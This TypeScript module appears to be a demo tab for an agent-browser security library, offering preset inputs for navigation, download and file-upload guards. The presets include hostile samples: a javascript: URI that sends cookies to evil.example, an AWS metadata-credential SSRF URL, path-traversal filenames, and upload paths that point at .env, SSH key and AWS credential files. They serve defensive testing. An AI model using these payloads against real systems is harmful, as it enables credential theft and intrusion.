import {
  evaluateDownloadArtifact,
  evaluateFileUploadPaths,
  evaluateNavigationTarget,
} from "@domclamp/core";
import { button, el, heading } from "../../shared/ui";

const NAV_PRESETS: Array<[string, string]> = [
  ["AWS IMDS SSRF", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"],
  ["Hex Loopback SSRF", "http://0x7f000001:8080/internal-admin"],
  ["Punycode Homograph", "https://xn--pple-43d.com/sso/login"],
  ["javascript: URI", "javascript:fetch('https://evil.example/?c='+document.cookie)"],
  ["Allowlisted Origin", "https://app.acme.com/billing/invoices"],
];

const DOWNLOAD_PRESETS: Array<[string, string, string]> = [
  ["Double-Extension Spoof", "invoice_Q4.pdf.exe", "application/x-msdownload"],
  ["Path Traversal", "../../etc/cron.d/backdoor.sh", "application/x-sh"],
  ["macOS DMG Dropper", "UpdateHelper.dmg", "application/x-apple-diskimage"],
  ["Safe PDF Receipt", "q4-statement-2026.pdf", "application/pdf"],
];

const UPLOAD_PRESETS: Array<[string, string]> = [
  ["Traversal to .env", "/app/uploads/../../.env"],
  ["SSH Private Key", "/Users/dev/.ssh/id_ed25519"],
  ["AWS Credentials", "/home/agent/.aws/credentials"],
  ["Safe PNG Receipt", "/app/uploads/receipt-1042.png"],
];

export function navGuardTab(): HTMLElement {
  // 1. Navigation SSRF & Redirect Card
  const navInput = el("input");
  navInput.type = "text";
  navInput.value = NAV_PRESETS[0]![1];
  navInput.style.width = "100%";
  navInput.setAttribute("aria-label", "Target navigation URL");
  const navAllow = el("input");
  navAllow.type = "text";
  navAllow.value = "https://app.acme.com";
  navAllow.style.width = "100%";
  navAllow.setAttribute("aria-label", "Allowlisted origin");
  const navOut = el("div", "stack");

  function evalNav() {
    const origins = navAllow.value.split(",").map(s => s.trim()).filter(Boolean);
    const v = evaluateNavigationTarget(navInput.value.trim(), { allowedOrigins: origins });
    navOut.replaceChildren(
      el("div", "row",
        el("span", "pill " + (v.allowed ? "good" : "bad"), v.allowed ? "NAVIGATION_ALLOWED" : v.reasonCode),
        el("span", "mono", v.normalizedOrigin ?? "origin: <blocked>")),
      el("p", "", v.reason),
    );
  }
  const navBtns = el("div", "row", ...NAV_PRESETS.map(([label, url]) => {
    const b = button(label, "ghost");
    b.addEventListener("click", () => { navInput.value = url; evalNav(); });
    return b;
  }));
  navInput.addEventListener("input", evalNav);
  navAllow.addEventListener("input", evalNav);
  evalNav();

  const navCard = el("section", "card",
    heading("Navigation SSRF, Scheme & Homograph Airlock", "shield", el("span", "pill", "safeGoto()")),
    el("div", "stack",
      navBtns,
      el("label", "", "Target URL", navInput),
      el("label", "", "Allowed Origins (comma-separated)", navAllow),
      navOut));

  // 2. Drive-by Download Card
  const dlName = el("input");
  dlName.type = "text";
  dlName.value = DOWNLOAD_PRESETS[0]![1];
  dlName.style.width = "100%";
  dlName.setAttribute("aria-label", "Suggested download filename");
  const dlMime = el("input");
  dlMime.type = "text";
  dlMime.value = DOWNLOAD_PRESETS[0]![2];
  dlMime.style.width = "100%";
  dlMime.setAttribute("aria-label", "Download MIME type");
  const dlOut = el("div", "stack");

  function evalDl() {
    const v = evaluateDownloadArtifact(dlName.value.trim(), dlMime.value.trim());
    dlOut.replaceChildren(
      el("div", "row",
        el("span", "pill " + (v.allowed ? "good" : "bad"), v.reasonCode),
        el("span", "mono", "sanitized=" + v.sanitizedFilename)),
      el("p", "", v.reason),
    );
  }
  const dlBtns = el("div", "row", ...DOWNLOAD_PRESETS.map(([label, fname, mime]) => {
    const b = button(label, "ghost");
    b.addEventListener("click", () => { dlName.value = fname; dlMime.value = mime; evalDl(); });
    return b;
  }));
  dlName.addEventListener("input", evalDl);
  dlMime.addEventListener("input", evalDl);
  evalDl();

  const dlCard = el("section", "card",
    heading("Drive-By Download & Double-Extension Airlock", "download", el("span", "pill", "checkDownload()")),
    el("div", "stack",
      dlBtns,
      el("label", "", "Suggested Filename", dlName),
      el("label", "", "Content-Type MIME", dlMime),
      dlOut));

  // 3. Sensitive File-Upload Exfiltration Card
  const upInput = el("input");
  upInput.type = "text";
  upInput.value = UPLOAD_PRESETS[0]![1];
  upInput.style.width = "100%";
  upInput.setAttribute("aria-label", "File path to attach to input[type=file]");
  const upDir = el("input");
  upDir.type = "text";
  upDir.value = "/app/uploads";
  upDir.style.width = "100%";
  upDir.setAttribute("aria-label", "Allowlisted upload directory");
  const upOut = el("div", "stack");

  function evalUp() {
    const dirs = upDir.value.split(",").map(s => s.trim()).filter(Boolean);
    const v = evaluateFileUploadPaths([upInput.value.trim()], { allowedDirectories: dirs });
    upOut.replaceChildren(
      el("div", "row", el("span", "pill " + (v.allowed ? "good" : "bad"), v.reasonCode)),
      el("p", "", v.reason),
      ...v.blockedPaths.map(bp => el("code", "mono", `raw=${bp.rawPath} -> canonical=${bp.canonicalPath} (${bp.reason})`)),
    );
  }
  const upBtns = el("div", "row", ...UPLOAD_PRESETS.map(([label, path]) => {
    const b = button(label, "ghost");
    b.addEventListener("click", () => { upInput.value = path; evalUp(); });
    return b;
  }));
  upInput.addEventListener("input", evalUp);
  upDir.addEventListener("input", evalUp);
  evalUp();

  const upCard = el("section", "card",
    heading("Sensitive File-Upload Exfiltration Airlock", "lock", el("span", "pill", "safeSetInputFiles()")),
    el("div", "stack",
      upBtns,
      el("label", "", "Agent File Path", upInput),
      el("label", "", "Allowlisted Directory", upDir),
      upOut));

  return el("div", "stack", navCard, dlCard, upCard);
}
